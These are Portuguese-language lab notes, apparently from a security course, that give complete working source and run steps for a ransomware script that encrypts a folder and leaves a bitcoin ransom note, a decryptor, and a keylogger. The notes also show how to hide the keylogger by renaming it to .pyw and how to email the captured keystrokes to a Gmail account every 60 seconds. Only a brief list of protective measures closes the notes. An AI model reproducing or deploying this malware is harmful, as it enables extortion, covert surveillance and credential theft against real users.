#Ransoware

#Criar hierarquia de pastas

MALWARE
  test_files
    *senhas.txt
    *dados_confidenciais.txt
*ransoware.py

#Adicionar arquivos com os dados

*senhas.txt (Arquivo de senhas da vítima)
  senha1: DIO_2025@hackers!@#

*dados_confidenciais.txt (Arquivo de dados da vítima)
  Antonio P McTetas
  a.tetas@gmail.com
  (15)9233-1294

*ransoware.py (Código para criptografar os arquivos da vítima)
  from cryptography.fernet import Fernet
  import os
  
  #1. Gerar uma chave de criptografia e salvar
  def gerar_chave():
      chave = Fernet.generate_key() 
      with open("chave.key", "wb") as chave_file:
          chave_file.write(chave)
  
  #2. Carregar a chave salva
  def carregar_chave():
      return open("chave.key", "rb").read()
  
  #3. Criptografar um único arquivo
  def criptografar_arquivo(arquivo, chave):
      f = Fernet(chave)
      with open(arquivo, "rb") as file:
          dados = file.read()
      dados_encriptados = f.encrypt(dados)
      with open(arquivo, "wb") as file:
          file.write(dados_encriptados)
  
  #4. Encontrar arquivos para criptografar 
  def encontrar_arquivos(diretorio):
      lista = []
      for raiz, _, arquivos in os.walk(diretorio):
          for nome in arquivos:
              caminho = os.path.join(raiz, nome)
              if nome != "ransoware.py" and not nome.endswith(".key"):
                  lista.append(caminho)
      return lista 
  
  #5. Mensagem de resgate
  def criar_mensagem_resgate():
      with open("LEIA ISSO.txt", "w") as f:
          f.write("Seus arquivos foram criptografados!\n")
          f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
          f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")
  
  #6. Execução principal
  def main():
      gerar_chave()
      chave = carregar_chave()
      arquivos = encontrar_arquivos("test_files")
      for arquivo in arquivos:
          criptografar_arquivo(arquivo, chave)
      criar_mensagem_resgate()
      print("Ransoware executado! Arquivos criptografos!")
  
  if __name__=="__main__":
      main()


#Rodar arquivo no terminal
  python .\ransoware.py

#Os dados serão criptografados e será gerado um arquivo de chave.key e LEIA ISSO.txt

MALWARE
  test_files
    *senhas.txt
    *dados_confidenciais.txt
*ransoware.py
*chave.key
*LEIA ISSO.txt

*chave.key (Chave para descriptografar)
  6TDSONObPIeLvKlaP6hF_bYqDMsdLclOk7FObdOrm90=

*LEIA ISSO.txt (Texto definido anteriormente com dados para o resgate)
  Seus arquivos foram criptografados!
  Envia 1 bitcoin para o endere�o X e envie o comprovante!
  Depois disso, enviaremos a chave para voc� recuperar seus dados!


#Adicionar o arquivo descriptografar.py

MALWARE
  test_files
    *senhas.txt
    *dados_confidenciais.txt
*ransoware.py
*chave.key
*descriptografar.py
*LEIA ISSO.txt


*descriptografar.py (Código para descriptografar o arquivo)

  from cryptography.fernet import Fernet
  import os
  
  def carregar_chave():
      return open("chave.key", "rb").read()
  
  def descriptografar_arquivo(arquivo,chave):
      f = Fernet(chave)
      with open(arquivo, "rb") as file:
          dados = file.read()
          dados_descriptografados = f.decrypt(dados)
      with open(arquivo, "wb") as file:
          file.write(dados_descriptografados)
  
  def encontrar_arquivos(diretorio):
      lista = []
      for raiz, _, arquivos in os.walk(diretorio):
          for nome in arquivos:
              caminho = os.path.join(raiz, nome)
              if nome != "ransoware.py" and not nome.endswith(".key"):
                  lista.append(caminho)
      return lista 
  
  def main():
      chave = carregar_chave()
      arquivos = encontrar_arquivos("test_files")
      for arquivo in arquivos:
          descriptografar_arquivo(arquivo, chave)
      print("Arquivos restaurados com sucesso")
  
  if __name__ == "__main__":
      main()


*#Rodar arquivo no terminal (Desriptografa os arquivos usando a chave.key)
  python .\desciptografar.py

  
#KeyLogger

 #Instalar o pyinput
   pip install pyinput

#Criar hierarquia de pastas

KEYLOGGER
    *keylogger.py

*keylogger.py (Código para capturar as teclas digitadas)  
  from pynput import keyboard 

  IGNORAR = {
      keyboard.Key.shift,
      keyboard.Key.shift_r,
      keyboard.Key.ctrl_l,
      keyboard.Key.ctrl_r,
      keyboard.Key.alt_l,
      keyboard.Key.alt_r,
      keyboard.Key.caps_lock,
      keyboard.Key.cmd
  }
  
  def on_press(key):
      try: 
          # se for uma tecla "normal" (letra, número, símboolo)
          with open("log.txt", "a", encoding="utf-8") as f:
              f.write(key.char)
  
      except AttributeError:
          with open("log.txt", "a", encoding="utf-8") as f:
              if key == keyboard.Key.space:
                  f.write(" ")
              elif key == keyboard.Key.enter:
                  f.write("\n")
              elif key == keyboard.Key.tab:
                  f.write("\t")
              elif key == keyboard.Key.backspace:
                  f.write(" ")
              elif key == keyboard.Key.esc:
                  f.write(" [ESC] ")
              elif key in IGNORAR:
                  pass 
              else:
                  f.write(f"[{key}] ")
  
  with keyboard.Listener(on_press=on_press) as listener:
      listener.join()

#Rodar arquivo keylogger.py no terminal(Iniciando o arquivo de captação de teclas)
  python .\keylogger.py

#Deixando o o Keylogger inivível(Renomear o arquivo de keylogger.py para keylogger.pyw)
  ren .\keylogger.py .\keylogger.pyw

#Criando arquivo para enviar os dados para email (Envia os logs por email)

KEYLOGGER
    *keylogger.py
    *keylogger_email.py

#Código do arquivo keylogger_email.py

  from pynput import keyboard 
  import smtplib
  from email.mime.text import MIMEText
  from threading import Timer 
  
  log = ""
  
  #CONFIGURAÇÕES DE E-MAIL 
  EMAIL_ORIGEM = "seu_email"
  EMAIL_DESTINO= "seu_email"
  SENHA_EMAIL = "senha gerada pelo google pass"
  
  def enviar_email():
      global log 
      if log:
          msg = MIMEText(log)
          msg['SUBJECT'] = "Dados capturados pelo keylogger"
          msg['From'] = EMAIL_ORIGEM
          msg['To']= EMAIL_DESTINO 
          
          try:
              server = smtplib.SMTP("smtp.gmail.com", 587)
              server.starttls()
              server.login(EMAIL_ORIGEM, SENHA_EMAIL)
              server.send_message(msg)
              server.quit()
          except Exception as e:
              print("Erro ao enviar", e)
      
          log = ""
  
      # Agendar o envio a cada 60 segundos
      Timer(60, enviar_email).start()
  
  def on_press(key):
      global log
      try:
          log+= key.char 
      except AttributeError:
          if key == keyboard.Key.space:
              log +=" "
          elif key == keyboard.Key.enter:
              log += "\n"
          elif keyboard.Key.backspace:
              log+="[<]"
          else:
              pass # Ignorar control, shift, etc...
  
  # Inicia o keylogger e o envio automático
  with keyboard.Listener(on_press=on_press) as listener:
      enviar_email()
      listener.join()

#Iniciar arquivo keylogger_email.py
  python .\keylogger_email.py

      
#Mendidas de proteção
  . Manter as pessoas informadas sobre os ataques e como evitar
  . Manter o sistema atualizado
  . Evitar o download de programas suspeitos
  . Usar conta padrão
  . Backup offline de dados
  . Acesso controlado a pastas
  . Usar cofres para gerenciar as senhas
  . Autenticação em duas etapas

  
